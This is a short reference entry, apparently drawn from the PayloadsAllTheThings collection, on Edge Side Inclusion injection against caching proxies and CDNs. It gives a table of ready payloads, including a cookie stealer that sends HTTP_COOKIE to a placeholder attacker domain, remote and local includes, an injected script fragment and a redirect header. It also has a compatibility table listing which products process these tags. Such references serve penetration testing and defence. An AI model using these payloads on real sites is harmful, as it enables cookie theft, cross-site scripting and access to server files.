---
id: patt-server-side-include-injection-edge-side-inclusion
name: Server Side Include Injection — Edge Side Inclusion
description: HTTP surrogates cannot differentiate between genuine ESI tags from the upstream server and malicious ones embedded in the HTTP response. This means that if an a
tags: [web, payloadsallthethings, ssi]
stage: search
domain: [web]
phase: expert
source: payloadsallthethings:Server Side Include Injection/README.md
---

## Edge Side Inclusion

HTTP surrogates cannot differentiate between genuine ESI tags from the upstream server and malicious ones embedded in the HTTP response. This means that if an attacker manages to inject ESI tags into the HTTP response, the surrogate will process and evaluate them without question, assuming they are legitimate tags originating from the upstream server.

Some surrogates will require ESI handling to be signaled in the Surrogate-Control HTTP header.

```ps1
Surrogate-Control: content="ESI/1.0"
```

| Description        | Payload                                                                                       |
| ------------------ | --------------------------------------------------------------------------------------------- |
| Blind detection    | `<esi:include src=http://[ATTACKER.DOMAIN.TLD]>`                                              |
| XSS                | `<esi:include src=http://[ATTACKER.DOMAIN.TLD]/XSSPAYLOAD.html>`                              |
| Cookie stealer     | `<esi:include src=http://[ATTACKER.DOMAIN.TLD]/?cookie_stealer.php?=$(HTTP_COOKIE)>`          |
| Include a file     | `<esi:include src="supersecret.txt">`                                                         |
| Display debug info | `<esi:debug/>`                                                                                |
| Add header         | `<!--esi $add_header('Location','http://[ATTACKER.DOMAIN.TLD]') -->`                          |
| Inline fragment    | `<esi:inline name="/attack.html" fetchable="yes"><script>prompt('XSS')</script></esi:inline>` |

| Software                     |  Includes | Vars |  Cookies | Upstream Headers Required | Host Whitelist |
| ---------------------------- | --------- | ---- | -------- | ------------------------- | -------------- |
| Squid3                       | Yes       | Yes  | Yes      | Yes                       | No             |
| Varnish Cache                | Yes       | No   | No       | Yes                       | Yes            |
| Fastly                       | Yes       | No   | No       | No                        | Yes            |
| Akamai ESI Test Server (ETS) | Yes       | Yes  | Yes      | No                        | No             |
| NodeJS' esi                  | Yes       | Yes  | Yes      | No                        | No             |
| NodeJS' nodesi               | Yes       | No   | No       | No                        | Optional       |
